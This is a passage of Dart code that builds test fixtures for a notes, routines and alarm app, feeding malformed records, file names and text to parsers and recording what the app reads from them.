          'reads': FileTexts.computerReads(kind, size, pages),
        },
    ],
    'tidy': [
      for (final text in [
        '  a \t\n\n\n\n b\u0085\u001bc \n',
        '\r\n\r\nTitle\r\rbody\u000b\u007f\u009f\u00a0 ',
        '\t\tindented\n\n\n',
        '',
        ' \n \n\t',
        'Grüße 😀\u2028next',
      ])
        {'text': text, 'kept': FileTexts.tidy(text)},
    ],
    'pages': [
      for (final pages in [
        ['Page 1 ', ' \n', '\nPage 3'],
        <String>[],
        ['', ' '],
        ['a\n\n\n\nb', 'c'],
      ])
        {'pages': pages, 'joined': FileTexts.joinPages(pages)},
    ],
    'blocks': [
      for (final format in [
        TextFormats.plain,
        TextFormats.markdown,
        TextFormats.code,
      ])
        for (final text in [
          ' # Lease\n\n**900** \\| x \n',
          '3 \\* 4 = 12, a_b and \\[x\\]\n\\- not a list',
          '',
        ])
          {
            'format': format,
            'text': text,
            'block': ExtractedText.markdownBlock(format, text),
          },
    ],
    'offers': [
      for (final (format, text) in [
        (TextFormats.plain, 'Call Ann\n\n${ExtractedText.header}\n# Lease'),
        (TextFormats.markdown, '${ExtractedText.header}\n# Lease'),
        (TextFormats.plain, '${ExtractedText.header}\n3 \\* 4'),
        (TextFormats.plain, '# Typed\n\n${ExtractedText.header}\nplain'),
        (
          TextFormats.plain,
          '${ExtractedText.header}\nA\n\n'
              '${ExtractedText.header}\n- item',
        ),
        (TextFormats.plain, '- typed, no block'),
      ])
        {
          'format': format,
          'text': text,
          'offers': ExtractedText.offersFormatting(format, text),
        },
    ],
  };
}

/// A zip of [parts], each deflated as office programs write them, dated
/// alike every time.
Uint8List _zipOf(Map<String, String> parts) {
  final archive = Archive();
  for (final MapEntry(:key, :value) in parts.entries) {
    archive.add(
      ArchiveFile.bytes(key, utf8.encode(value))
        ..compression = CompressionType.deflate,
    );
  }
  return ZipEncoder().encodeBytes(archive, modified: DateTime.utc(2026));
}

/// The parts of a workbook of two sheets in another order than their
/// files, with shared strings, a phonetic guide, a truth value and an
/// inline string.
const _workbook = {
  'xl/workbook.xml':
      '<workbook xmlns:r="r"><sheets>'
      '<sheet name="Costs" sheetId="2" r:id="rId2"/>'
      '<sheet name="Empty" r:id="rId3"/>'
      '<sheet name="Notes" sheetId="1" r:id="rId1"/></sheets></workbook>',
  'xl/_rels/workbook.xml.rels':
      '<Relationships>'
      '<Relationship Id="rId1" Target="worksheets/sheet1.xml"/>'
      '<Relationship Id="rId2" Target="/xl/worksheets/sheet2.xml"/>'
      '<Relationship Id="rId3" Target="./worksheets/sheet3.xml"/>'
      '</Relationships>',
  'xl/sharedStrings.xml':
      '<sst><si><t>Rent</t></si><si><r><t>Pow</t></r><r><t>er</t></r>'
      '<rPh><t>ignored</t></rPh></si><si/></sst>',
  'xl/worksheets/sheet1.xml':
      '<worksheet><sheetData><row><c t="str"><v>x</v></c></row>'
      '</sheetData></worksheet>',
  'xl/worksheets/sheet2.xml':
      '<worksheet><sheetData>'
      '<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1"><v>950.5</v></c>'
      '</row><row r="2"><c t="s"><v> 1 </v></c><c/><c t="b"><v>1</v></c>'
      '<c/></row><row r="3"><c t="inlineStr"><is><t>a\nb</t></is></c>'
      '<c t="s"><v>0x1</v></c><c t="s"><v>+1</v></c></row><row r="4"/>'
      '</sheetData></worksheet>',
  'xl/worksheets/sheet3.xml': '<worksheet><sheetData/></worksheet>',
};

/// Grant values as a Device of a later version may write them, for the
/// `markers` scenario's `markers.json`.
const _grantValues = [
  '{"profile":"p","role":"member"}',
  '{"profile":"p","role":"manager","v":1}',
  '{"profile":"p","role":"viewer"}',
  '{"profile":"p","role":"member","v":2}',
  '{"profile":"p","role":"member","v":1.5}',
  '{"profile":"p","role":"member","v":1.0}',
  '{"profile":"p","role":"member","v":"1"}',
  '{"profile":"p","role":"member","v":null}',
  '{"profile":"p","role":"member","until":"2027"}',
  '{"profile":"p"}',
  '{"profile":"","role":"member"}',
  '{"role":"member"}',
  'member',
];

/// Profile records as a Device of a later version may write them.
const _laterRecords = [
  '{"id":"p","name":"A","version":1}',
  '{"id":"p","name":"A","v":1,"version":2}',
  '{"id":"p","name":"A","v":2,"version":3}',
  '{"id":"p","name":"A","v":1.0,"version":3}',
  '{"id":"p","name":"A","v":"1","version":3}',
  '{"id":"p","name":"A","pronouns":"she","version":3}',
  '{"id":"p","name":{"en":"A"},"v":2,"version":3}',
  '{"id":"p","name":"A","picture":"%%","v":2,"version":3}',
  '{"id":"p","name":"A","picture":"AQID","v":2,"version":3}',
  '{"id":"p","name":"A","picture":"%%","version":3}',
  '{"id":"p","name":"A","v":2}',
  '{"name":"A","v":2,"version":3}',
];

/// Schedule fields as a Device of a later version may write them.
const _laterSchedules = <Map<String, String>>[
  {'start': '2026-01-01', 'times': '08:00', 'rule': 'FREQ=DAILY'},
  {'start': '2026-01-01', 'times': '', 'scheduleVersion': '1'},
  {'start': '2026-01-01', 'times': '08:00', 'scheduleVersion': '2'},
  {'start': '2026-01-01', 'times': '08:00', 'scheduleVersion': '01'},
  {'start': '2026-01-01', 'times': '08:00', 'scheduleVersion': ''},
  {'scheduleVersion': '2'},
  {'start': '2026-01-01', 'times': '08:00,'},
  {'start': '2026-01-01', 'times': '8:00'},
  {'start': '2026-01-01', 'times': '08:00,08:00'},
  {'start': '2026-01-01', 'rule': 'FREQ=DAILY;BYEASTER=1'},
  {'start': '2026-13-01'},
  {'times': '08:00'},
  {},
];

/// Planned sounds as the plan names them, and as it may not.
const _plannedSounds = <String?>[
  null,
  'shipped:chime',
  'shipped:bell',
  'shipped:marimba',
  'shipped:pulse',
  'shipped:rising',
  'shipped:urgent',
  'shipped:',
  'shipped:cowbell',
  'shipped:Bell',
  'Shipped:bell',
  'bell',
  'content://media/internal/audio/media/42',
  '/home/ada/bell.wav',
];

/// What the `rings` scenario comes to (obf-1256): the shipped sounds,
/// each Routine's Ring read, what [_plannedSounds] name, and at held
/// moments with this Device's sound and Quiet Hours the sound each alarm
/// of the plan names, on [_europe]. Leaves the clock held as it was.
Map<String, Object?> _rings(Store store) {
  final routines = Routines(store);
  final ids = store.entitiesOfType(RoutineKeys.typeRoutine)..sort();
  final held = _held;
  final checks = <(DateTime, Map<String, String>)>[
    // Monday 08:00 in winter time: the app's own sound and Re-nag
    // interval, Quiet Hours off.
    (
      DateTime.utc(2026, 1, 5, 7),
      {
        'alarmSound': '',
        'quietHours': '',
        'quietHoursOff': 'true',
        'renagMinutes': '',
      },
    ),
    // The same moment with this Device's sound, in Quiet Hours around
    // the pills' morning.
    (
      DateTime.utc(2026, 1, 5, 7),
      {
        'alarmSound': 'content://media/internal/audio/media/42',
        'quietHours': '07:30-08:30',
        'quietHoursOff': '',
        'renagMinutes': '30',
      },
    ),
  ];
  final result = {
    'shippedSounds': shippedSounds,
    'routines': [
      for (final id in ids)
        if (routines.byId(id) case final r?)
          {
            'id': r.id,
            'sound': r.sound,
            'renagMinutes': r.renag?.inMinutes,
            'escalation': r.escalation,
            'ringNewer': r.ringNewer,
          },
    ],
    'shippedSoundOf': [
      for (final planned in _plannedSounds) [planned, shippedSoundOf(planned)],
    ],
    'checks': [
      for (final (now, local) in checks)
        () {
          _held = now;
          for (final MapEntry(:key, :value) in local.entries) {
            store.setLocalSetting(key, value);
          }
          final plan = Alarms(store).plan(_europe);
          return {
            'now': now.toIso8601String(),
            'local': local,
            'alarmCount': plan.length,
            // Each Routine's sounds over the whole plan, as first named.
            'sounds': {
              for (final id in ids)
                id: [
                  ...{
                    for (final a in plan)
                      if (a.routineId == id) a.sound,
                  },
                ],
            },
            // Each Routine's Re-nag intervals over the whole plan, in
            // minutes, as first named (obf-1257).
            'renags': {
              for (final id in ids)
                id: [
                  ...{
                    for (final a in plan)
                      if (a.routineId == id) a.renag.inMinutes,
                  },
                ],
            },
            'alarms': [
              for (final a in plan.take(_alarmsShown))
                {
                  'id': a.id,
                  'escalation': a.escalation,
                  'renagMinutes': a.renag.inMinutes,
                  'quiet': a.quiet?.toString(),
                  'silent': a.silentAt(a.at, _europe),
                  'sound': a.sound,
                  'shipped': shippedSoundOf(a.sound),
                },
            ],
          };
        }(),
    ],
  };
  _held = held;
  return result;
}

/// Sounds a plan or a Routine may name, and the hash [ownSoundOf] reads
/// in each (obf-1258).
final _ownSoundsNamed = <String?>[
  null,
  'own:${'0123456789abcdef' * 4}',
  'own:${'0123456789ABCDEF' * 4}',
  'own:${'0' * 63}',
  'own:${'0' * 65}',
  'own:${'0' * 63}g',
  'own:',
  'Own:${'0' * 64}',
  ' own:${'0' * 64}',
  'shipped:chime',
  'bell',
];

/// Carriers of a sound of one's own as another Device may have written
/// them, read as data (obf-1258).
const _ownSoundCarriers = <String?>[
  null,
  '',
  'not json',
  '[1]',
  '{}',
  '{"ms":4000}',
  '{"ms":0,"name":"a.m4a"}',
  '{"ms":-1,"name":"a.m4a"}',
  '{"ms":3.5}',
  '{"ms":3.0}',
  '{"ms":4e3}',
  '{"ms":"4000"}',
  '{"ms":true}',
  '{"ms":9007199254740992}',
  '{"ms":9007199254740993}',
  r'{"name":"C:\\x\\Pills\u202E.m4a"}',
  r'{"name":"/x/../y\u0007z.m4a "}',
  '{"name":""}',
  '{"name":".."}',
  '{"name":" "}',
  '{"name":7}',
  '{"name":null,"ms":5}',
];

/// What the `own-sounds` scenario comes to (obf-1258): each Routine read,
/// the sounds the plan names with the bytes here (the writer's store) and
/// without (its log alone), the blobs missing and let go, [ownSoundOf]
/// and carriers read as data; then read again with the entries from
/// elsewhere, written to `desk.jsonl` and `ben.jsonl`, before and after
/// this Device's next change (`next.jsonl`).
Map<String, Object?> _ownSounds(Store writer, Directory out) {
  List<Object?> read(Store store) {
    final routines = Routines(store);
    return [
      for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
        if (routines.byId(id) case final r?)
          {
            'id': r.id,
            'sound': r.sound,
            'ownSound': switch (r.ownSound) {
              null => null,
              final o => {'hash': o.hash, 'name': o.name, 'ms': o.ms},
            },
            'ringNewer': r.ringNewer,
          },
    ];
  }

  Map<String, Object?> blobs(Store store) => {
    'missing': store.missingBlobs(),
    'removed': store.removedBlobs(),
  };
  // Each Routine's sounds over the whole plan, as first named.
  Map<String, Object?> planned(Store store) {
    final plan = Alarms(store).plan(_europe);
    return {
      for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
        id: [
          ...{
            for (final a in plan)
              if (a.routineId == id) a.sound,
          },
        ],
    };
  }

  String id(String name) =>
      _ownSoundIds[name] ?? (throw StateError('no $name'));
  final bare = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_seed),
  );
  final desk = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 9),
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  final ben = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 2, 10),
    newKey: () => SigningKey.fromSeed(_restoredSeed),
  )..setLocalSetting('author', 'Ben');
  final reader = Store.inMemory(
    clock: () => DateTime.utc(2026, 1, 3),
    newKey: () => SigningKey.fromSeed(_seed),
  )..setLocalSetting('author', 'Ada');
  try {
    for (final e in writer.allEntries()) {
      bare.insert(e);
    }
    final result = <String, Object?>{
      'ids': {'door': id('door'), 'cat': id('cat')},
      'routines': read(writer),
      'with': {'planned': planned(writer), ...blobs(writer)},
      'without': {'planned': planned(bare), ...blobs(bare)},
      'ownSoundOf': [
        for (final named in _ownSoundsNamed) [named, ownSoundOf(named)],
      ],
      'carriers': [
        for (final value in _ownSoundCarriers)
          () {
            final o = OwnSound.read('a' * 64, value);
            return [
              value,
              {'name': o.name, 'ms': o.ms, 'value': o.value},
            ];
          }(),
      ],
    };
    // The writer's second Device chose the chime for the door meanwhile.
    desk.append(id('door'), RoutineKeys.sound, 'chime');
    // Ben rings a sound of his own on the shared Routine, the Owner's let
    // go, as a modified app would.
    final cat = id('cat');
    final theirs = ben.putSound(_ownSound('ben'));
    final ours = writer.current(cat, RoutineKeys.sound);
    ben
      ..append(cat, RoutineKeys.soundFile(theirs), '{"ms":1}')
      ..append(cat, RoutineKeys.sound, '${RoutineKeys.ownSoundPrefix}$theirs');
    if (ownSoundOf(ours) case final hash?) {
      ben.append(cat, RoutineKeys.soundFile(hash), null);
    }
    _write(File('${out.path}/desk.jsonl'), _log(desk));
    _write(File('${out.path}/ben.jsonl'), _log(ben));
    for (final e in [
      ...writer.allEntries(),
      ...desk.allEntries(),
      ...ben.allEntries(),
    ]) {
      reader.insert(e);
    }
    reader.rememberDevice(
      PairedDevice(
        id: desk.deviceId,
        name: 'Desk',
        fingerprint: '',
        host: null,
        port: null,
        lastSync: DateTime.utc(2026, 1, 2, 12),
      ),
    );
    final before = {
      'routines': read(reader),
      ...blobs(reader),
      'knowsTheirs': reader.knowsBlob('$ownSoundKind/$theirs'),
    };
    final mark = reader.currentSeq();
    Routines(reader).setSound(id('door'), 'bell');
    _writeAfter(reader, mark, File('${out.path}/next.jsonl'));
    return {
      ...result,
      'desk': desk.deviceId,
      'ben': ben.deviceId,
      'before': before,
      'after': {'routines': read(reader), ...blobs(reader)},
    };
  } finally {
    bare.close();
    desk.close();
    ben.close();
    reader.close();
  }
}

/// What the values of a later version in the `markers` log come to.
Map<String, Object?> _markers(Store store) {
  final routines = Routines(store);
  final notes = Notes(store);
  final ids = store.entitiesOfType(RoutineKeys.typeRoutine)..sort();
  final area = Places(store).areas().single.id;
  final devices = ['ben', 'cara', 'dan', 'laptop', store.deviceId];
  return {
    'routines': [for (final r in routines.all()) r.id]..sort(),
    'newer': [
      for (final r in routines.newer()) {'id': r.id, 'noteId': r.noteId},
    ],
    'newerOfNote': {
      for (final note in notes.all())
        note.id: [for (final r in routines.newerOfNote(note.id)) r.id],
    },
    'scheduleIsNewer': {
      for (final id in ids)
        id: Routines.scheduleIsNewer(store.currentFields(id)),
    },
    // Each Routine's Ring as read, a later one with no sound (obf-1256).
    'rings': {
      for (final id in ids)
        if (routines.byId(id) case final r?)
          id: {
            'sound': r.sound,
            'renagMinutes': r.renag?.inMinutes,
            'escalation': r.escalation,
            'ringNewer': r.ringNewer,
            'isNewer': Routines.ringIsNewer(store.currentFields(id)),
          },
    },
    'areaName': Places(store).areaById(area)?.name,
    'people': [
      for (final p in store.people(area))
        {
          'id': p.id,
          'role': p.role?.name,
          'newer': p.newer,
          'devices': p.devices,
        },
    ],
    'devices': {
      for (final d in devices)
        d: {
          'access': store.accessIn(area, device: d).name,
          'role': store.grantsOf(area)?.grantOf(d)?.role?.name,
          'newer': store.grantsOf(area)?.grantOf(d)?.newer,
          'sharedWith': store.areasSharedWith(d).toList()..sort(),
        },
    },
    'mayWriteIn': store.mayWriteIn(area),
    'mayManage': store.mayManage(area),
    'overrides': {
      for (final id in ['ben', 'cara'])
        id: {
          'name': store.personOverride(id)?.name,
          'newer': store.overrideIsNewer(id),
        },
    },
    'grantValues': {
      for (final v in _grantValues)
        v: switch (Grant.parse(v)) {
          final g? => {'profile': g.profile, 'role': g.role?.name},
          null => null,
        },
    },
    'records': {
      for (final r in _laterRecords)
        r: {
          'newer': Profile.recordIsNewer(r),
          'profile': switch (Profile.parse(r)) {
            final p? => {
              'id': p.id,
              'name': p.name,
              'picture': switch (p.picture) {
                final bytes? => base64.encode(bytes),
                null => null,
              },
              'version': p.version,
            },
            null => null,
          },
        },
    },
    'schedules': [
      for (final fields in _laterSchedules)
        {
          'fields': fields,
          'schedule': Routines.scheduleOf(fields) != null,
          'newer': Routines.scheduleIsNewer(fields),
        },
    ],
  };
}

/// The European wall clock [days] days on: the scenario's clock moves by
/// seconds, the Agenda by days.
WallClock _frogDay(int days) =>
    (utc) => _europe(utc).add(Duration(days: days));

Map<String, Object?> _frog(Frog frog) => {
  'id': frog.id,
  'noteId': frog.noteId,
  'spawned': frog.spawned.toUtc().toIso8601String(),
  'done': frog.done?.toUtc().toIso8601String(),
  'trashed': frog.trashed?.toUtc().toIso8601String(),
};

/// What the Frogs of [store] come to: each Frog, the lists, and the
/// "Eat a frog" section today and on the days after, written nowhere.
Map<String, Object?> _frogs(Store store) {
  final frogs = Frogs(store);
  final ids = store.entitiesOfType(FrogKeys.typeFrog)..sort();
  List<String> listed(List<Frog> list) => [for (final f in list) f.id];
  Map<String, Object?> section(FrogsToday today) => {
    'today': '${today.today}',
    'shown': listed(today.shown),
    'eaten': today.eaten,
    'canSwap': today.canSwap,
    'visible': today.visible,
  };
  return {
    'frogs': [
      for (final id in ids)
        if (frogs.byId(id) case final frog?) _frog(frog),
    ],
    'open': listed(frogs.open()),
    'done': listed(frogs.done()),
    'rotation': listed(frogs.rotation()),
    'ofNote': {
      for (final note in Notes(store).all())
        note.id: listed(frogs.ofNote(note.id)),
    },
    'today': [
      for (var days = -1; days <= 2; days++)
        section(frogs.today(_frogDay(days))),
    ],
  };
}

/// What the Routines of the `history` scenario come to: the schedules
/// each had, each with what is Done, and at held moments with this
/// Device's snoozes, Streaks setting and the day its weeks start on, the
/// history of each. Leaves the clock held as it was.
Map<String, Object?> _history(Store store) {
  final routines = Routines(store);
  final ids = store.entitiesOfType(RoutineKeys.typeRoutine)..sort();
  String find(String text) => [
    for (final id in ids)
      if (routines.byId(id) case final r? when routines.note(r)?.text == text)
        id,
  ].single;
  final pills = find('Take the pills');
  final sport = find('Sport');
  String? iso(DateTime? at) => at?.toUtc().toIso8601String();
  Map<String, Object?> adherence(Adherence a) => {
    'done': a.done,
    'missed': a.missed,
    'share': a.share,
  };
  Map<String, Object?> history(RoutineHistory h) => {
    'today': '${h.today}',
    'weekStart': h.weekStart,
    'currentStreak': h.currentStreak,
    'longestStreak': h.longestStreak,
    'lastSevenDays': [
      for (final d in h.lastSevenDays)
        ['${d.day}', d.done, d.missed, d.open, d.empty],
    ],
    'thisWeek': adherence(h.thisWeek),
    'thisMonth': adherence(h.thisMonth),
    'last30Days': adherence(h.last30Days),
    'january': adherence(h.adherence(Day(2026, 1, 1), Day(2026, 1, 31))),
    'firstWeek': [
      for (final e in h.between(Day(2026, 1, 1), Day(2026, 1, 7)))
        e.occurrence.key,
    ],
    'entries': [
      for (final e in h.entries)
        {
          'occurrence': e.occurrence.key,
          'status': e.status.name,
          'start': iso(e.start),
          'missedAt': iso(e.missedAt),
          'doneAt': iso(e.doneAt),
          'snoozedUntil': iso(e.snoozedUntil),
          'timing': e.timing?.name,
        },
    ],
  };
  final checks = <(DateTime, int, Map<String, String>)>[
    // Friday afternoon after the last writes: snoozes of the Routine and
    // the Session, garbled ones and one of a Routine not held.
    (
      DateTime.utc(2026, 1, 9, 13),
      DateTime.monday,
      {
        'snoozes': jsonEncode({
          '$pills@2026-01-09T09:00': DateTime.utc(
            2026,
            1,
            9,
            8,
            20,
          ).toIso8601String(),
          '$pills@2026-01-03T08:00': DateTime.utc(
            2026,
            1,
            3,
            7,
            30,
          ).toIso8601String(),
          '$sport@2026-01-06T07:00': DateTime.utc(
            2026,
            1,
            6,
            6,
            40,
          ).toIso8601String(),
          '$sport@2026-01-09T07:00': 'soon',
          '$sport@2026-01-05T07:00': 5,
          'routine:none@2026-01-09T09:00': DateTime.utc(
            2026,
            1,
            9,
            8,
            20,
          ).toIso8601String(),
        }),
        'streaksOff': '',
      },
    ),
    // Sunday evening, weeks starting on Sunday, Streaks off.
    (
      DateTime.utc(2026, 1, 11, 20),
      DateTime.sunday,
      {'snoozes': '{}', 'streaksOff': 'true'},
    ),
    // Sunday noon after the clock skipped 02:00 to 03:00.
    (
      DateTime.utc(2026, 3, 29, 12),
      DateTime.monday,
      {'snoozes': '{}', 'streaksOff': 'garbled'},
    ),
    // A new month, weeks starting on Thursday.
    (
      DateTime.utc(2026, 4, 1, 8),
      DateTime.thursday,
      {'snoozes': '', 'streaksOff': 'false'},
    ),
  ];
  final held = _held;
  try {
    return {
      'spans': {
        for (final id in ids)
          id: [
            for (final s in scheduleSpans(store.history(id)))
              {
                'from': iso(s.from),
                'until': iso(s.until),
                'start': '${s.schedule.start}',
                'times': [for (final t in s.schedule.times) '$t'],
                'rule': s.schedule.rule?.format(),
              },
          ],
      },
      'routines': [
        for (final id in ids)
          if (routines.byId(id) case final routine?) _routine(routine),
      ],
      'checks': [
        for (final (now, weekStart, local) in checks)
          () {
            _held = now;
            local.forEach(store.setLocalSetting);
            return {
              'now': iso(now),
              'weekStart': weekStart,
              'local': local,
              'streaksOn': store.streaksOn,
              'histories': {
                for (final id in ids)
                  if (routines.byId(id) case final routine?)
                    id: history(
                      routines.history(routine, _europe, weekStart: weekStart),
                    ),
              },
            };
          }(),
      ],
    };
  } finally {
    _held = held;
  }
}

/// What the Sessions of [store] come to: the kind of each Note, each
/// Note that is a Session with its setup and the Routines that run it;
/// each Routine running a Session with its pool,
/// counts and rule, what it picks from and may pick, its Routine with
/// what is Done, and today's Occurrences with their picks the day
/// before the clock held and the days after, written nowhere.
Map<String, Object?> _sessions(Store store) {
  final sessions = Sessions(store);
  final routines = Routines(store);
  Map<String, Object?> occurrence(SessionOccurrence o) => {
    'session': o.session.id,
    'occurrence': o.occurrence.key,
    'picks': [
      for (final pick in o.picks)
        {
          'noteId': pick.noteId,
          'text': pick.note?.text,
          'targets': {
            for (final MapEntry(:key, :value)
                in (pick.tally?.targets ?? const <String, double>{}).entries)
              key: encodeTallyNumber(value),
          },
          'entries': [for (final e in pick.entries) e.id],
        },
    ],
    'canSwap': o.canSwap,
    'complete': o.complete,
  };
  final noteIds = store.entitiesOfType(NoteKeys.typeNote)..sort();
  return {
    'kinds': {for (final id in noteIds) id: NoteKinds(store).of(id).name},
    'setups': [
      for (final id in noteIds)
        if (sessions.setupOf(id) case final setup?)
          {
            'noteId': id,
            'pool': setup.pool,
            'count': setup.count,
            'counts': {
              for (final weekday in setup.counts.keys.toList()..sort())
                '$weekday': setup.counts[weekday],
            },
            'rule': setup.rule.name,
            'heldBy': setup.heldBy,
            'runs': [for (final s in sessions.ofNote(id)) s.id],
            'picksFrom': sessions.pool(setup),
            'pastRuns': [
              for (final days in const [0, 4])
                [
                  for (final run in sessions.runs(id, _frogDay(days)))
                    {
                      'routine': run.routineId,
                      'occurrence': run.occurrence.key,
                      'picks': [
                        for (final p in run.picks)
                          {'noteId': p.noteId, 'done': p.done},
                      ],
                    },
                ],
            ],
          },
    ],
    'sessions': [
      for (final s in sessions.all())
        {
          'id': s.id,
          'noteId': s.routine.noteId,
          'pool': s.pool,
          'count': s.count,
          'counts': {
            for (final weekday in s.counts.keys.toList()..sort())
              '$weekday': s.counts[weekday],
          },
          'rule': s.rule.name,
          'picksFrom': sessions.pool(s.setup),
          'choices': sessions.choices(s.id),
        },
    ],
    'routines': [
      for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
        if (routines.byId(id) case final routine?) _routine(routine),
    ],
    'today': [
      for (var days = -1; days <= 4; days++)
        [for (final o in sessions.today(_frogDay(days))) occurrence(o)],
    ],
  };
}

/// What the Tallies of [store] come to: every Tally with its fields, the
/// entries of each, everyone's and the user's own, its removed entries,
/// its charts by day, week, month and year on the European wall clock,
/// and the units converted, shown and read.
/// A Checklist as the fixtures list it.
Map<String, Object?> _checklist(Checklist list) => {
  'making': list.making,
  'lines': [
    for (final l in list.lines)
      {
        'id': l.id,
        'text': l.text,
        'checked': l.checked,
        'checkedAt': l.checkedAt?.toIso8601String(),
        'parent': l.parent,
        'order': l.order,
      },
  ],
  'checkedCount': list.checkedCount,
  'count': list.count,
};

/// The lines of text the fixtures read as Lines: blanks, indents of
/// every kind of white space, and marks.
const _rows = [
  '',
  '   ',
  'Socks',
  '  Blue',
  '\tRed',
  ' \u00a0Nbsp',
  '\u00a0Lead nbsp',
  '\u2003Em space',
  '\ufeffBom',
  'Trailing \u3000',
  '✓ Tent',
  '  ✓ Pegs',
  '✓',
  '✓ ',
  '✓x',
  '✓  Two spaces',
  '✓ ✓ Twice',
];

/// Lines of a formatted text as they become Lines: without the mark of
/// an item or a quote.
const _markdownRows = [
  '- Socks',
  '  - Blue',
  '* Tent',
  '\t+ ✓ Pegs',
  '+',
  '- ',
  '-Knife',
  '1. Map',
  '123456789. Big',
  '1234567890. Too long',
  '12) Paren',
  '1.',
  '> Torch',
  '>Close',
  '>',
  '   > Three spaces',
  '    > Four spaces',
  '> - Both',
  '- > Both',
  '# Heading',
  '**Bold**',
  '- \u00a0Nbsp',
  '-\tTab',
];

/// First lines of a typed text as they name a list made of it (#309),
/// beside [_rows] and [_markdownRows]: headings of each level and none,
/// and lines ending in ":".
const _headingRows = [
  '#',
  '# Weekly',
  '#\tTab',
  '## Two',
  '###### Six',
  '####### Seven',
  '#tag',
  '#\u00a0Nbsp',
  '  # Indented',
  '    # Four spaces',
  '# Title #',
  '#  \u3000Wide ',
  '# Weekly:',
  'Shopping:',
  ':',
  'Milk: 2',
  '✓ Done:',
  '- Fruit:',
  'Fruit :\u00a0',
];

/// Typed texts as they become a list (#309), each read plain and
/// formatted.
const _listTexts = [
  '',
  'Socks',
  'Socks\nTent',
  '# Weekly\nSocks\n  Blue',
  'Shopping:\r\nMilk\r✓ Eggs',
  '\n# Weekly\nSocks',
  '  \nSocks',
  '- Socks\n- ✓ Tent',
  '## Trip\n- Map\n  - Pen',
  '✓ Socks\n  Blue',
];

/// Each Checklist of [store] with its Lines, the one-pass read of them
/// all, which Notes may become one, what each goes back to as a plain
/// Note, and how lines of text and keys are read and made.
/// The kind of each Note of [store], with its name and description
/// (#188).
Map<String, Object?> _kinds(Store store) {
  final ids = store.entitiesOfType(NoteKeys.typeNote)..sort();
  return {
    for (final id in ids)
      id: {
        'kind': NoteKinds(store).of(id).name,
        'name': NoteKinds.name(Notes(store).byId(id)!.text),
        'description': NoteKinds.description(Notes(store).byId(id)!.text),
      },
  };
}

Map<String, Object?> _checklists(Store store) {
  final lists = Checklists(store);
  final ids = store.entitiesOfType(NoteKeys.typeNote)..sort();
  final keys = ['', 'V', 'Vz', 'z', 'zzz', '0V', 'Zy'];
  final pairs = [
    ['', 'V'],
    ['', '1'],
    ['', '0V'],
    ['V', 'W'],
    ['V', 'V05'],
    ['V', 'X'],
    ['VV', 'W'],
    ['Vz', 'W'],
    ['0', '01'],
    ['y', 'z'],
    ['yz', 'z'],
    ['a', 'azzzV'],
  ];
  return {
    'lists': {
      for (final id in ids)
        if (lists.byNote(id) case final list?) id: _checklist(list),
    },
    'ofNotes': [...lists.ofNotes(ids).keys],
    'mayMake': {for (final id in ids) id: lists.mayMake(id)},
    'agenda': [
      for (final (:list, :shows) in lists.agendaRows())
        {
          'note': list.noteId,
          'open': list.openCount,
          'count': list.count,
          'shows': shows.code,
        },
    ],
    'onAgenda': {for (final id in ids) id: lists.onAgenda(id).code},
    'mayShowOnAgenda': {for (final id in ids) id: lists.mayShowOnAgenda(id)},
    // On the day of the last write and the day after (#276).
    'checkedToday': [
      for (final moment in [_tick, _tick.add(const Duration(days: 1))])
        _checklistsCheckedToday(store, moment),
    ],
    'plain': {
      for (final id in ids)
        if (lists.byNote(id) case final list?)
          id: Checklists.plainText(Notes(store).byId(id)!.text, list),
    },
    'rows': [
      for (final row in _rows)
        switch (parseLine(row)) {
          null => null,
          final l => {'text': l.text, 'indent': l.indent, 'checked': l.checked},
        },
    ],
    'markdownRows': [
      for (final row in [..._rows, ..._markdownRows])
        switch (parseLine(row, markdown: true)) {
          null => null,
          final l => {'text': l.text, 'indent': l.indent, 'checked': l.checked},
        },
    ],
    'headingNames': [
      for (final row in [..._rows, ..._markdownRows, ..._headingRows])
        headingName(row),
    ],
    'listsOfText': [
      for (final text in _listTexts)
        for (final markdown in [false, true])
          switch (listOfText(text, markdown: markdown)) {
            (:final name, :final lines) => {
              'name': name,
              'lines': [
                for (final l in lines)
                  {'text': l.text, 'indent': l.indent, 'checked': l.checked},
              ],
            },
          },
    ],
    'split': splitLines('a\r\nb\rc\n\nd\r\r\n'),
    'after': {for (final k in keys) k: LineOrder.after(k)},
    'between': [
      for (final [a, b] in pairs) [a, b, LineOrder.between(a, b)],
    ],
    'valid': {
      for (final k in ['', 'V', 'V0', '0', 'a1', 'é', 'a-b', 'zz'])
        k: LineOrder.isValid(k),
    },
    'routines': [
      for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
        if (Routines(store).byId(id) case final routine?) _routine(routine),
    ],
    'occurrences': {
      for (final id in store.entitiesOfType(RoutineKeys.typeRoutine)..sort())
        if (Routines(store).byId(id) case final routine?)
          id: {
            for (final o in routine.schedule.between(
              Day(2026, 1, 1),
              Day(2026, 1, 4),
            ))
              if (lists.forOccurrence((routineId: id, occurrence: o))
                  case final list?)
                o.key: _checklist(list),
          },
    },
    'now': [
      for (var days = -1; days <= 3; days++)
        {
          'occurrenceNow': {
            for (final id in ids)
              if (lists.byNote(id) != null)
                id: switch (lists.occurrenceNow(id, _frogDay(days))) {
                  null => null,
                  final on => [on.routineId, on.occurrence.key],
                },
          },
          'shownNow': {
            for (final MapEntry(:key, :value)
                in lists.ofNotesNow(ids, _frogDay(days)).entries)
              key: _checklist(value),
          },
        },
    ],
  };
}

/// The Checklists' Agenda rows of [store] with the Lines checked today, at
/// [moment] on the European wall clock: each list, how it shows and the
/// ids of its Lines checked that day (#276). Leaves the clock held as it
/// was.
Map<String, Object?> _checklistsCheckedToday(Store store, DateTime moment) {
  final held = _held;
  _held = moment;
  final wall = _frogDay(0);
  final today = Day.today(moment, wall);
  final rows = [
    for (final (:list, :shows) in Checklists(
      store,
    ).agendaRows(checkedToday: wall))
      {
        'note': list.noteId,
        'open': list.openCount,
        'shows': shows.code,
        'checkedToday': [
          for (final l in list.lines)
            if (l.checkedOn(today, wall)) l.id,
        ],
      },
  ];
  _held = held;
